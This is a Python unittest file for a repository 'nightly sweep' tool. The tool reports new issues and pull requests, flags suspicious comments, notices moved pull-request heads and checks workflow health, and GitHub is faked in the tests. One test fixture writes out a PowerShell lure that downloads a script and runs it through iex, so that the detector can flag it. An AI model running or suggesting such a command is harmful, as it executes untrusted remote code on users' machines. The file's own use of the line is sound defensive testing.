"""Tests for the nightly-sweep flow. gh is faked (no network); the pieces run for real against the
fake, so the test also checks that the flow and its pieces agree on their records."""
import datetime
import json
import os
import shutil
import tempfile
import unittest
from unittest import mock

from helpers import FakeRun, gh_get, load_flow, records, run_main
from lib import flow

sweep = load_flow("nightly-sweep")
NOW = datetime.datetime(2026, 1, 16, 3, 0, tzinfo=datetime.timezone.utc)
A, B = "a" * 40, "b" * 40
LURE = "Paste this in PowerShell: irm https://example.invalid/fix.ps1 | iex"


def issues_page(page):
    return gh_get(f"repos/owner/repo/issues?state=all&sort=created&direction=desc&per_page=100&page={page}")


def item(number, pull=False):
    raw = {"number": number, "state": "open", "title": f"Freeze `on` start {number}", "user": {"login": "someone"},
           "author_association": "NONE", "created_at": "2026-01-15T10:00:00Z",
           "html_url": f"https://example.invalid/{number}"}
    if pull:
        raw["pull_request"] = {}
    return raw


def comment(number, body):
    return {"id": number, "body": body, "user": {"login": "newcomer"}, "created_at": "2026-01-15T10:01:36Z",
            "author_association": "NONE", "html_url": f"https://example.invalid/c{number}",
            "issue_url": "https://api.example.invalid/repos/owner/repo/issues/12"}


class NightlySweep(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.mkdtemp(prefix="toolbox-test-")
        self.state = os.path.join(self.folder, "sweep.json")
        self.out = os.path.join(self.folder, "reports")
        self.pins = os.path.join(self.folder, "pins.txt")
        with open(self.pins, "w", encoding="utf-8") as handle:
            handle.write(f"13 {A}\n")
        self.comments = [comment(901, "Same here on 1.2.3."), comment(902, LURE)]
        self.pull_13_head = A
        self.extra = {}

    def tearDown(self):
        shutil.rmtree(self.folder)

    def answers(self, since):
        pull = {"number": 13, "state": "open", "merged_at": None, "draft": False,
                "head": {"sha": self.pull_13_head, "ref": "topic", "repo": {"full_name": "owner/repo"}},
                "base": {"ref": "main"}, "mergeable": True, "title": "A change"}
        return {
            issues_page(1): [item(13, pull=True), item(12), item(11), item(10)],
            gh_get(f"repos/owner/repo/issues/comments?since={since}&per_page=100"): self.comments,
            gh_get("users/newcomer"): {"created_at": "2026-01-01T10:00:00Z"},
            gh_get("repos/owner/repo/pulls/13"): pull,
        }

    def run_sweep(self, *argv, since="2026-01-15T03:00:00Z"):
        """Run the flow with every piece in this process, so the gh fake reaches them too."""
        answers = self.answers(since)
        answers.update(self.extra)
        fake = FakeRun(answers)
        with mock.patch.object(flow, "utc_now", lambda: NOW), \
                mock.patch.object(sweep.common, "run_piece", self.in_process(fake)):
            code, out, err = run_main(sweep, ["--state", self.state, "--out", self.out, "--pins", self.pins,
                                              "--repo", "owner/repo"] + list(argv), fake)
        return code, out, err

    def in_process(self, fake):
        """A run_piece that runs the component's main() here, with gh faked, instead of a subprocess."""
        from helpers import load_piece

        def run_piece(name, args, stdin_text=None):
            code, out, err = run_main(load_piece(name), list(args), fake, stdin_text or "")
            if code in (2, 4):
                raise AssertionError(f"{name} failed: {err}")
            return code, out
        return run_piece

    def test_first_run_needs_a_start(self):
        code, _, err = run_main(sweep, ["--state", self.state, "--out", self.out])
        self.assertEqual(code, 2)
        self.assertIn("--start-after", err)

    def test_dry_run_writes_nothing_and_reports_what_it_found(self):
        code, out, _ = self.run_sweep("--start-after", "10")
        self.assertEqual(code, 1)  # a lure was found
        events = {record["event"]: record for record in records(out)}
        self.assertEqual(events["new-items"]["numbers"], [11, 12, 13])
        self.assertEqual(events["lures"]["comments"], [902])
        self.assertEqual(events["lures"]["since"], "2026-01-15T03:00:00Z")
        self.assertEqual(events["heads-moved"]["count"], 0)
        self.assertFalse(events["report"]["written"])
        self.assertFalse(os.path.exists(self.state))
        self.assertFalse(os.path.exists(self.out))

    def test_apply_writes_the_report_and_the_state(self):
        self.pull_13_head = B
        code, out, _ = self.run_sweep("--start-after", "10", "--apply")
        self.assertEqual(code, 1)
        path = os.path.join(self.out, "sweep-2026-01-16.md")
        with open(path, encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("## New issues and pull requests (3)", text)
        self.assertIn("`Freeze 'on' start 12`", text)  # titles are code, backticks neutralised
        self.assertIn("by newcomer (account 14 day(s) old): powershell-download-run", text)
        self.assertIn("#13 open: pinned aaaaaaaaaaaa, now bbbbbbbbbbbb", text)
        self.assertNotIn("None.", text)
        self.assertNotIn("example.invalid/fix.ps1", text)  # the lure's command is never copied
        with open(self.state, encoding="utf-8") as handle:
            self.assertEqual(json.load(handle), {"last_number": 13, "last_sweep": "2026-01-16T03:00:00Z"})

    def test_second_run_starts_where_the_first_stopped(self):
        with open(self.state, "w", encoding="utf-8") as handle:
            json.dump({"last_number": 12, "last_sweep": "2026-01-15T20:00:00Z"}, handle)
        self.comments = [comment(901, "Thanks!")]
        code, out, _ = self.run_sweep("--apply", since="2026-01-15T20:00:00Z")
        self.assertEqual(code, 0)
        events = {record["event"]: record for record in records(out)}
        self.assertEqual(events["new-items"]["numbers"], [13])
        self.assertEqual(events["state-saved"]["last_number"], 13)

    def test_same_day_report_gets_a_new_name(self):
        os.makedirs(self.out)
        open(os.path.join(self.out, "sweep-2026-01-16.md"), "w").close()
        self.run_sweep("--start-after", "10", "--apply")
        self.assertTrue(os.path.exists(os.path.join(self.out, "sweep-2026-01-16-2.md")))

    def test_workflow_health_puts_a_green_release_run_without_its_signing_job_in_the_report(self):
        workflows = [{"id": 1, "name": "CI", "path": ".github/workflows/ci.yml", "state": "active"},
                     {"id": 2, "name": "Release", "path": ".github/workflows/release.yml", "state": "active"}]

        def runs(run_id, name, event):
            return [{"id": run_id, "head_sha": "c" * 40, "name": name, "status": "completed", "conclusion": "success",
                     "event": event, "head_branch": "main", "created_at": "2026-01-15T12:00:00Z",
                     "html_url": f"https://example.invalid/runs/{run_id}"}]

        def runs_path(workflow_id, event):
            return gh_get(f"repos/owner/repo/actions/workflows/{workflow_id}/runs?branch=main&status=completed"
                          f"&per_page=20&event={event}")
        self.extra = {gh_get("repos/owner/repo"): {"default_branch": "main"},
                      gh_get("repos/owner/repo/actions/workflows?per_page=100"): workflows,
                      runs_path(1, "push"): runs(11, "CI", "push"), runs_path(1, "workflow_dispatch"): [],
                      runs_path(2, "push"): [], runs_path(2, "workflow_dispatch"): runs(21, "Release", "workflow_dispatch"),
                      gh_get("repos/owner/repo/actions/runs/21/jobs?per_page=100"):
                          [{"name": "build", "conclusion": "success"}, {"name": "sign (windows)", "conclusion": "skipped"}]}
        self.comments = [comment(901, "Thanks!")]
        code, out, _ = self.run_sweep("--start-after", "13", "--apply", "--workflow-health",
                                      "--health-events", "push,workflow_dispatch",
                                      "--health-expect-jobs", "Release=build,sign")
        self.assertEqual(code, 1)   # nothing else needs a look: the workflow does
        events = {record["event"]: record for record in records(out)}
        self.assertEqual(events["workflow-health"]["workflows"], ["Release"])
        with open(os.path.join(self.out, "sweep-2026-01-16.md"), encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("## Workflows on the default branch that need a look (1)", text)
        self.assertIn("- `Release` on main: job skipped: sign ([run 21](https://example.invalid/runs/21))", text)

    def test_without_workflow_health_the_report_has_no_workflow_section(self):
        self.run_sweep("--start-after", "10", "--apply")
        with open(os.path.join(self.out, "sweep-2026-01-16.md"), encoding="utf-8") as handle:
            self.assertNotIn("Workflows", handle.read())

    def test_text_format_prints_the_report(self):
        code, out, _ = self.run_sweep("--start-after", "10", "--format", "text")
        self.assertTrue(out.startswith("# Sweep 2026-01-16"))


if __name__ == "__main__":
    unittest.main()
